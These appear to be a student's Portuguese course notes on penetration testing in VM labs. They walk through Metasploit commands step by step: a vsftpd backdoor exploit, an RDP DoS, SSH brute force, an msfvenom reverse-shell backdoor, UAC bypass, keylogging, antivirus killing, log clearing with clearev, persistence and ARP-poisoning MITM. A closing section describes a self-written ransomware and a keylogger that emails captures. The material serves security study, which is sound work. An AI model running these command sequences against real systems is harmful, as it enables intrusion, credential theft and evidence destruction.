# Avançando na Análise e Proteção contra Ataques Cibernéticos

## Técnicas de Exploração de Vulnerabilidades

## Explorando falhas no FTP

### Introdução

O FTP é um dos métodos de compartilhamento de dados mais antigos e ainda usados.

Embora as equipes de TI e os usuários de negócios estejam familiarizados com ele, o FTP carece de muitos requisitos vitais de segurança, conformidade e fluxo de trabalho nas organizações modernas, especialmente em segurança de dados.

### Vulnerabilidades no FTP

- Anonymous authentication: permite acessar o servidor FTP sem credenciais, usando o usuário "anonymous", o que expõe os arquivos a qualquer pessoa que se conecte.
- Directory traversal attack: manipula o caminho dos arquivos (ex.: usando `../`) para escapar do diretório permitido e acessar arquivos fora dele no servidor.
- Cross-site scripting: injeção de scripts maliciosos que são executados no navegador de outros usuários; em interfaces web de FTP, nomes de arquivo ou respostas do servidor podem carregar esse código.
- Dridex: trojan bancário que rouba credenciais financeiras, geralmente espalhado por e-mails com anexos maliciosos, podendo usar servidores FTP comprometidos para hospedar e distribuir suas cargas.

### Metasploit

O Metasploit é uma ferramenta utilizada por cibercriminosos e hackers éticos para investigar vulnerabilidades em redes e servidores.

#### Ferramentas do Metasploit

- msfconsole: modo console;
- msfweb: interface gráfica via browser;
- msfpayload: gerar e customizar payloads;
- msfcli: interface de automatização de invasão;
- msflogdump: exibirá as sessões de arquivos de log.

### Payloads

Módulos para exploit, que são de três tipos:

- Singles: payloads completos e autossuficientes, enviados de uma vez só, sem precisar baixar nada depois (ex.: adicionar um usuário no alvo).
- Stagers: payload pequeno que apenas estabelece a conexão entre o atacante e o alvo e baixa o stage (a carga maior).
- Stages: componentes maiores baixados pelos stagers, que entregam a funcionalidade real da invasão (ex.: o Meterpreter).

### Prática

1. Inicio e faço login na máquina do Metasploitable (rodando em VM).
2. Crio uma flag básica no Metasploitable, dentro de um arquivo de texto — meu objetivo é acessar essa flag usando o FTP (Protocolo de Transferência de Arquivos).
3. Inicio o Kali Linux e abro o `msfconsole`, também em VM.
4. No `msfconsole`, busco um exploit para o vsftpd com `search vsftpd` (a falha é da versão 2.3.4 do vsftpd, que é uma aplicação).
5. Para saber mais sobre o exploit que vou usar: `info exploit/unix/ftp/vsftpd_234_backdoor`.
6. Essa vulnerabilidade já foi removida, mas um alvo que ainda rode essa versão do vsftpd continua vulnerável.
7. Seleciono o exploit com `use exploit/unix/ftp/vsftpd_234_backdoor`.
8. Configuro o IP de destino (IP do Metasploitable) com `set rhosts [ip de destino]`.
9. Vejo os payloads disponíveis com `show payloads`.
10. Seleciono o payload escolhido com `set payload payload/cmd/unix/interact`.
11. Inicio o ataque com `exploit`.
12. E pronto, acessei. Consigo ver a flag que criei no Metasploitable.


## Ataque DoS no RDP

### Introdução

RDP é a abreviação de *Remote Desktop Protocol*, sendo uma opção para controlar um sistema de computador remotamente.

### RDP

O serviço RDP pode ser configurado por administradores de sistemas Windows para ser executado em TCP (geralmente na porta 3389) e/ou na porta UDP (3389).

### Ataques RDP

Os ataques RDP são tentativas de agentes de ameaças de acessar um host de desktop remoto ou privilégios administrativos do cliente para reconhecimento, comando e controle e movimentação lateral.

### Tipos de ataques RDP

- Calling Into Robinhood: refere-se ao abuso do acesso RDP (obtido por força bruta ou credenciais vazadas) para implantar o ransomware RobbinHood, que criptografa os arquivos e exige resgate — técnica ligada a ataques de grande impacto contra prefeituras, como o de Baltimore.
- SamSam Ransomware: ransomware que invade redes explorando o RDP por força bruta, move-se lateralmente pela rede e criptografa vários sistemas de uma vez antes de cobrar o resgate.

### Prevenção

- Autenticação multifator e requisitos complexos de credenciais de acesso;
- Estabelecer políticas de bloqueio de conta para tentativas de força bruta;
- Controle de acesso baseado em função (RBAC) para consoles RDP;
- Restrições de acesso RDP baseadas em firewall.

### Prática

1. Pego o IP da máquina alvo, no caso um Windows XP rodando em VM.
2. Acesso o `msfconsole` no Kali Linux.
3. Procuro pelos exploits disponíveis para RDP com `search rdp`.
4. Encontro o que quero usar e carrego o módulo com `use auxiliary/dos/windows/rdp/ms12_020_maxchannelids`.
5. Defino o IP da máquina alvo com `set rhosts [ip do alvo]`.
6. Rodo com `run` e pronto: a máquina alvo sofre um DoS pelo RDP, dá tela azul e reinicia.

## Explorando falhas no SSH

### SSH

O protocolo SSH é utilizado para a comunicação remota entre dispositivos, sendo executado na porta 22.

### Metasploit SSH

Utiliza-se o ataque de força bruta com arquivos de usuários e senhas para encontrar credenciais.

### Prática

1. Encontro o IP alvo do Metasploitable.
2. Acesso o `msfconsole` no Kali.
3. Pesquiso pelo módulo com `search ssh-login`.
4. Carrego o módulo com `use auxiliary/scanner/ssh/ssh-login`.
5. Uso `info` para ver o que precisa ser configurado.
6. Crio as wordlists que serão usadas no brute force: `nano password.txt` e `nano users.txt` (as combinações que coloquei nesses arquivos é que serão testadas).
7. Defino o host alvo com `set rhosts [ip do alvo]`.
8. Aponto a wordlist de usuários com `set USER_FILE /home/kali/users.txt`.
9. Aponto a wordlist de senhas com `set PASS_FILE /home/kali/password.txt`.
10. Rodo o exploit, e ele executa o brute force com base nas wordlists.
11. Com `sessions`, abro a sessão com a máquina remota cuja credencial foi encontrada (com base na wordlist).


## Adicionando backdoor em um executável

### Backdoor

Backdoor é definido como o uso de qualquer malware, vírus ou tecnologia para obter acesso não autorizado ao aplicativo, sistema ou rede, driblando a segurança implementada.

### Tipos de ataques com backdoor

- Spyware: malware que espiona a vítima de forma silenciosa, coletando dados como teclas digitadas, senhas e navegação, e enviando tudo ao atacante.
- Ransomware: criptografa os arquivos da vítima e exige um pagamento (resgate) para liberar o acesso novamente.
- DDoS: usa a máquina comprometida como parte de uma botnet para sobrecarregar um alvo com tráfego e deixá-lo indisponível.
- Cryptojacking: usa de forma oculta os recursos (CPU/GPU) da máquina infectada para minerar criptomoedas em benefício do atacante.

### Proteção contra backdoor

- Rotatividade de senhas;
- Monitoramento de atividades da rede;
- Cautela ao instalar programas;
- Antivírus.

### Meterpreter

Meterpreter, ou Meta-Interpreter, é um payload que funciona por injeção de DLL.

O Meterpreter reside inteiramente na memória do anfitrião e não deixa vestígios no disco rígido, o que o torna de difícil detecção nas técnicas forenses.

### Prática

1. No Kali Linux, pego o IP da minha máquina atacante com `ifconfig`, para o payload saber para onde se conectar.
2. Gero um executável malicioso com o msfvenom, embarcando um payload Meterpreter que se conecta de volta ao Kali: `msfvenom -p windows/meterpreter/reverse_tcp LHOST=[ip do Kali] LPORT=4444 -f exe -o backdoor.exe`.
3. Entrego o arquivo `backdoor.exe` à máquina alvo (um Windows rodando em VM), por exemplo por um servidor web ou compartilhamento.
4. Abro o `msfconsole` no Kali para preparar o listener (handler) que vai receber a conexão.
5. Carrego o handler com `use exploit/multi/handler`.
6. Configuro o mesmo payload que usei no msfvenom: `set payload windows/meterpreter/reverse_tcp`.
7. Configuro o IP e a porta de escuta com `set lhost [ip do Kali]` e `set lport 4444`.
8. Inicio o listener com `exploit`.
9. Na máquina alvo, executo o `backdoor.exe`.
10. A conexão volta para o Kali e o handler abre uma sessão Meterpreter.
11. Com a sessão Meterpreter aberta, tenho acesso ao alvo e posso executar comandos (ex.: `sysinfo`, `shell`).

## Para lembrar

O curso de Exploração tem como objetivo explorar falhas, garantir acesso, executar ações e extrair dados de computadores vulneráveis, em quatro etapas. No FTP, as vulnerabilidades citadas são Anonymous authentication, Directory traversal attack, Cross-site scripting e Dridex, e o ataque é feito com o Metasploit, cujos payloads são de três tipos: Singles, Stagers e Stages. No RDP, que roda em TCP e/ou UDP (geralmente na porta 3389), os ataques tentam acessar um host de desktop remoto ou privilégios administrativos, e a prevenção inclui autenticação multifator, bloqueio de conta, RBAC e restrições por firewall. No SSH, que roda na porta 22, o Metasploit faz força bruta com arquivos de usuários e senhas. Por fim, um backdoor é o uso de malware, vírus ou tecnologia para obter acesso não autorizado driblando a segurança, e o Meterpreter é um payload que reside na memória do anfitrião e não deixa vestígios no disco.

## Pós-Exploração em Sistemas Comprometidos

## Escalonamento de privilégios no Windows

### Introdução

Pós-exploração refere-se a quaisquer ações tomadas após a abertura de uma sessão.

### Pós exploração

Uma sessão é um shell aberto de uma exploração bem-sucedida ou ataque de força bruta, que por sua vez pode ser um shell padrão ou Meterpreter.

### Escalonamento de privilégios

O escalonamento de privilégios também é uma das técnicas mais comuns que os invasores usam para descobrir e exfiltrar dados valiosos e confidenciais.

Para um hacker, o escalonamento de privilégios é a arte de aumentar os privilégios desde o acesso inicial, normalmente um usuário padrão ou conta de aplicativo, até o administrador, root ou até mesmo o acesso total ao sistema.

### Prática

1. Abro o `msfconsole` no Kali Linux.
2. Carrego o handler com `use multi/handler`.
3. Configuro o payload para criar um shell reverso e controlar a máquina: `set payload windows/meterpreter/reverse_tcp`.
4. Defino o host local com `set lhost [ip]`.
5. Defino a porta com `set lport 4444`.
6. Inicio o listener com `run`.
7. Quando o alvo abre o arquivo com o backdoor, consigo começar a escalar os privilégios.
8. Com `get system`, assumo o administrador do sistema.
9. Com `getpid`, vejo o PID do processo usado pelo backdoor (se o usuário fechar esse arquivo, minha sessão é encerrada).
10. Com `ps`, listo os PIDs disponíveis.
11. Com `migrate [pid]`, migro o backdoor para um processo que fica normalmente em execução.
12. Agora consigo acessar o shell desse Windows.
13. Encerro a sessão do backdoor para usar outro exploit com `background` (a sessão continua em segundo plano e eu volto ao `msfconsole`).
14. Vejo as sessões ativas com `sessions`.
15. Procuro os exploits que atuam sobre o UAC com `search uac`.
16. Carrego o que vou usar com `use exploit/windows/bypassuac`.
17. Vejo as opções com `show options`.
18. Configuro o payload com `set payload windows/meterpreter/reverse_tcp`.
19. Com `show targets`, vejo as arquiteturas x86 e x64; como o Windows alvo é x86, defino `set target 0`.
20. Defino o host local com `set lhost [ip do Kali]`.
21. Defino a porta com `set lport 2022`.
22. Aponto a sessão do backdoor com `set session 1`.
23. Rodo o exploit com `exploit`.
24. Com isso assumo o usuário como administrador, com controle praticamente completo do sistema.

## Extração de dados com Metasploit

### Prática

1. Já tenho uma sessão estabelecida no usuário alvo.
2. Há uma flag no alvo que preciso localizar e extrair.
3. Desligo o antivírus com `run killav`.
4. Crio outra sessão com o host remoto com `run vnc`.
5. Com o VNC rodando, consigo ver a tela do alvo.
6. Com `screenshare`, vejo a tela da mesma forma, mas no navegador.
7. Com `keyscan_start`, inicio um sniffer que captura tudo o que o usuário digita.
8. Com `keyscan_dump`, vejo o que o sniffer capturou.
9. Para parar, uso `keyscan_stop`.
10. Com `clearev`, limpo os logs (evidências).
11. Fecho a sessão com `background`.
12. Entro na sessão com `sessions 3` para começar a buscar a flag.
13. Procuro arquivos `.txt` na pasta de usuários com `search -d C:/Users -f *.txt`.
14. Vejo os arquivos encontrados; para ver as opções de uso, `download -h`.
15. Baixo o arquivo desejado com `download C:/Users/[usuario]/Documents/[nome do arquivo]`.
16. Para subir um arquivo ao alvo, uso `upload [arquivo] [local de destino]`.


## Módulos de pós exploração no Metasploit

### Tipos de módulos

- Extract credentials: coletam credenciais armazenadas no alvo (senhas salvas, hashes, tokens);
- Privilege escalation modules: buscam elevar os privilégios da sessão atual para administrador ou SYSTEM;
- Information gathering: coletam informações do sistema alvo (SO, rede, aplicações instaladas, se é máquina virtual);
- Spy / Capture: capturam a atividade do usuário (tela, teclas digitadas, webcam).

### Prática

1. Pego o IP da máquina alvo.
2. Continuo dentro do `exploit/multi/handler`, no `msfconsole` do Kali Linux.
3. Carrego o módulo de migração com `use post/windows/manage/migrate`, que migra a sessão Meterpreter para outro processo em execução, deixando-a mais estável e discreta e evitando que ela caia se o processo do backdoor for fechado.
4. Com `show options`, vejo que a única exigência é definir a sessão.
5. Defino a sessão com `set session 1`.
6. Rodo com `run`.
7. O módulo migra automaticamente para outro PID.
8. O próximo módulo verifica se o alvo é uma máquina virtual: `use post/windows/gather/checkvm`.
9. Rodo com `run`.
10. Aparece a mensagem dizendo se é máquina virtual.
11. Enumero as pastas compartilhadas com `use post/windows/gather/enum_shares`.
12. Defino a sessão com `set session 1` e rodo com `exploit`.
13. Ele identifica os shares (pastas compartilhadas), e posso executar módulos sobre elas.
14. Enumero as aplicações em execução com `use post/windows/gather/enum_applications`.
15. Defino `set session 3` e ele enumera os processos rodando.
16. Vejo o que o usuário acessou com `use post/windows/gather/dumplinks`.
17. Defino a sessão e rodo com `run`; aparece tudo o que foi acessado.
18. Coleto credenciais com `use post/windows/gather/credentials/credential_collector`.
19. Defino `set session 1` e rodo com `run`.
20. Faço um ARP scan com `use post/windows/gather/arp_scanner`.
21. Defino `set rhosts [ip do alvo]` e a sessão, e rodo com `run`.
22. Procuro exploits locais sugeridos com `use post/multi/recon/local_exploit_suggester`.
23. Defino `set session 1` e rodo com `run`.
24. Para automatizar o que fiz na mão, uso um script de resource: deixo o backdoor rodando e volto ao Kali para escrever o arquivo.
25. Crio o arquivo de comandos (rc de *run commands*) com `nano meterpreter.rc`.
26. Dentro do nano, escrevo `use exploit/multi/handler`.
27. Escrevo `set payload windows/meterpreter/reverse_tcp`.
28. Escrevo `set lhost [ip de quem estabelece]`.
29. Escrevo `set lport 4444` (o mesmo do backdoor).
30. Escrevo `exploit -z` (para jogar a sessão para segundo plano).
31. Salvo com `Ctrl + O` e saio do nano com `Ctrl + X`.
32. Executo o arquivo com `msfconsole -r meterpreter.rc`.
33. O `msfconsole` inicia, estabelece a conexão com o alvo e joga a sessão para segundo plano.


## Persistência de sessão com Metasploit

A persistência permite configurar o Meterpreter para manter a conexão com o alvo, sem depender que ele rode algo para iniciar a sessão.

### Prática

1. Abro o `msfconsole` no Kali Linux.
2. Carrego o handler com `use exploit/multi/handler`.
3. Configuro o payload com `set payload windows/meterpreter/reverse_tcp`.
4. Vejo as opções com `show options`.
5. Defino o host local com `set lhost [ip da máquina local]`.
6. Defino a porta com `set lport 4444`.
7. Inicio o listener com `exploit`.
8. Para usar o módulo de persistência, envio a sessão para segundo plano com `background`.
9. Carrego o módulo com `use exploit/windows/local/persistence_service`, que cria um executável na pasta de arquivos temporários do Windows da vítima, de modo que não é eliminado quando o usuário reinicia ou apaga algo.
10. Vejo o que o módulo pede com `show options`.
11. Com `sessions`, confirmo a sessão já aberta que vou utilizar.
12. Aponto a sessão com `set session 1`.
13. Defino o host local com `set lhost [ip local]`.
14. Defino a porta com `set lport 2022`.
15. Rodo o exploit com `exploit`.


## Para lembrar

O curso de Pós Exploração trata do que se faz depois da abertura de uma sessão, que é um shell aberto por uma exploração bem-sucedida ou por força bruta, podendo ser um shell padrão ou Meterpreter. O escalonamento de privilégios aumenta os privilégios desde o acesso inicial, normalmente um usuário padrão ou conta de aplicativo, até administrador, root ou acesso total ao sistema, e é uma das técnicas mais comuns para descobrir e exfiltrar dados valiosos. A extração de dados é feita com o Meterpreter, do Framework Metasploit, e os módulos de pós exploração são de quatro tipos: Extract credentials, Privilege escalation modules, Information gathering e Spy / Capture. Por fim, o script persistence do Metasploit permite configurar um Meterpreter (ouvinte) persistente no sistema da vítima, mantendo a conexão mesmo após a reinicialização.

## Man in the Middle: Ataques e Mitigações

## O que é um ataque do tipo Man in the Middle?

Um ataque Man in the Middle é um tipo de ataque de espionagem, em que os invasores interrompem uma conversa ou transferência de dados existente.

Depois de se inserirem no "meio" da transferência, os atacantes fingem ser ambos participantes legítimos.

O material lista:

- interceptação de informações e dados;
- envio de links maliciosos ou outras informações;
- camuflado.

### Conceitos chaves

- tipo de sequestro de sessão;
- os invasores se inserem como **retransmissores** ou **proxies** em uma conexão;
- exploração em tempo real do tráfego.

### Exemplos de ataques

- interceptação de dados;
- acesso de senhas e roubo de fundos.


### Ferramentas

- Wireshark;
- Ettercap;
- Cain e Abel;
- Bettercap;
- máquinas virtuais.

### Conclusão

Man in the middle é um dos tipos de ataques mais críticos, dado o seu alto potencial de danos.

## Capturando dados da rede


### Wireshark

O Wireshark é um analisador de protocolo de rede ou um aplicativo que captura pacotes de uma conexão de rede.

Pacote é o nome dado a uma unidade discreta de dados em uma rede Ethernet típica.

O Wireshark é um sniffer de rede, ou seja, é uma aplicação que lê pacotes de dados que atravessam a rede dentro da camada TCP/IP (*Transmission Control Protocol/Internet Protocol*).

O que o Wireshark faz:

- captura de pacotes: ouve uma conexão de rede em tempo real e captura fluxos inteiros de tráfego;
- filtragem: é capaz de fatiar e filtrar os dados usando filtros;
- visualização: permite a visualização do conteúdo dos pacotes capturados.

### Prática

1. Uso o Kali Linux e o Metasploitable.
2. Acesso o DVWA (*Damn Vulnerable Web Application*).
3. Pego o IP da máquina do Metasploitable.
4. No navegador, acesso `[ip da máquina]/dvwa`.
5. Abro o Wireshark (no Kali) para farejar a troca de informações.
6. Inicio a captura no Wireshark.

## Manipulando a rede

### Ettercap

O Ettercap é um conjunto abrangente para ataques Man in the Middle.

Possui sniffing de conexões ao vivo, filtragem de conteúdo em tempo real e muitos outros recursos.

Suporta dissecção ativa e passiva de muitos protocolos e inclui muitos recursos para análise de rede e host.

### Modos de operação

- **Baseado em IP**: os pacotes são filtrados com base na origem e destino IP;
- **MAC**: os pacotes são filtrados com base no endereço MAC, útil para sniffing conexões através de um gateway;
- **ARP**: utiliza o envenenamento ARP para sniffar em uma LAN entre dois hosts (full-duplex);
- **PublicARP**: usa o envenenamento ARP para sniffar em uma LAN de um host vítima para todos os outros (half-duplex).

### Prática

1. Abro o terminal do Linux como root.
2. Inicio o Ettercap em modo gráfico com `ettercap -G`.
3. Faço a varredura da rede para encontrar os hosts.
4. Encontro alguns IPs.
5. Adiciono meu servidor como target 1.
6. Adiciono meu computador cliente como target 2.
7. Inicio o sniffing.
8. Abro o Wireshark para ver o tráfego de rede.
9. No terminal do Kali, configuro o redirecionamento de tráfego para conseguir capturá-lo.
10. Viro root com `sudo su`.
11. Habilito o encaminhamento de pacotes (de 0 para 1) com `echo 1 > /proc/sys/net/ipv4/ip_forward`.
12. Configuro o envenenamento ARP para confundir a tabela de roteamento dos hosts e capturar o tráfego.
13. Inicio o sniffing: tudo o que trafegar entre o Windows e o Metasploitable eu capturo no Kali.
14. O Wireshark começa a mostrar o tráfego ARP.
15. Quando alguém loga no DVWA, o Ettercap captura o usuário e a senha, por ser HTTP, sem criptografia.

## Para lembrar

Um ataque Man in the Middle é um tipo de ataque de espionagem em que os invasores interrompem uma conversa ou transferência de dados existente e, depois de se inserirem no "meio", fingem ser ambos participantes legítimos. É um tipo de sequestro de sessão, com os invasores atuando como retransmissores ou proxies e explorando o tráfego em tempo real, e é um dos ataques mais críticos pelo seu alto potencial de danos. O Wireshark é um sniffer de rede que captura pacotes em tempo real, filtra os dados e permite ver o conteúdo dos pacotes capturados. O Ettercap é um conjunto abrangente para ataques Man in the Middle, com sniffing de conexões ao vivo e filtragem de conteúdo em tempo real, e tem quatro modos de operação: baseado em IP, MAC, ARP e PublicARP.

## Desafio - Simulando um Malware de Captura de Dados em Python e Aprendendo a se Proteger

### O que é malware

Malware é a abreviação de *malicious software* (software malicioso): qualquer programa ou código feito propositalmente para causar algum dano.

### Tipos de malware

- Vírus: código que se anexa a um arquivo ou programa legítimo e se espalha quando ele é executado.
- Worm: se replica e se espalha sozinho pela rede, sem precisar de um arquivo hospedeiro.
- Spyware: espiona a vítima de forma silenciosa, coletando dados e enviando ao atacante.
- Trojan: se disfarça de programa legítimo para enganar a vítima e abrir acesso ao atacante.
- Keylogger: registra as teclas digitadas para capturar senhas e outros dados.
- Ransomware: criptografa os arquivos da vítima e exige um resgate para liberá-los.

### Prática: Ransomware

Criei um ransomware em `Modulo 05 - Malwares/ransomware`. Ele gera uma chave, criptografa os arquivos de uma pasta de teste (`test-files`) e cria um arquivo com a mensagem de resgate; um script separado usa a mesma chave para restaurar os arquivos.

1. Entro na pasta do ransomware com `cd "Modulo 05 - Malwares/ransomware"`.
2. Executo o ransomware com `python3 ransomware.py` (ele criptografa os arquivos em `test-files` e cria o `Leia isso.txt`).
3. Para restaurar, executo `python3 descriptografar.py`, que usa a `chave.key` gerada para descriptografar os arquivos.

### Prática: Keylogger

Criei um keylogger em `Modulo 05 - Malwares/keylogger`. Ele usa a biblioteca `pynput` para registrar as teclas digitadas; há uma versão que grava em um arquivo `log.txt` e outra que envia o que foi capturado por e-mail em intervalos de tempo.

1. Entro na pasta do keylogger com `cd "Modulo 05 - Malwares/keylogger"`.
2. Executo o keylogger com `python3 keylogger.pyw` (as teclas digitadas vão para o `log.txt`).

### Para lembrar

Malware é qualquer software feito para causar dano, e os principais tipos são vírus, worm, spyware, trojan, keylogger e ransomware. Na prática, simulei dois deles em Python, em ambiente controlado: um ransomware, que criptografa arquivos de uma pasta de teste e pede resgate (com um script separado para restaurar usando a chave gerada), e um keylogger, que registra as teclas digitadas em um arquivo (com uma variante que envia os dados por e-mail). O objetivo do desafio é entender como esses malwares funcionam por dentro para saber se proteger deles.



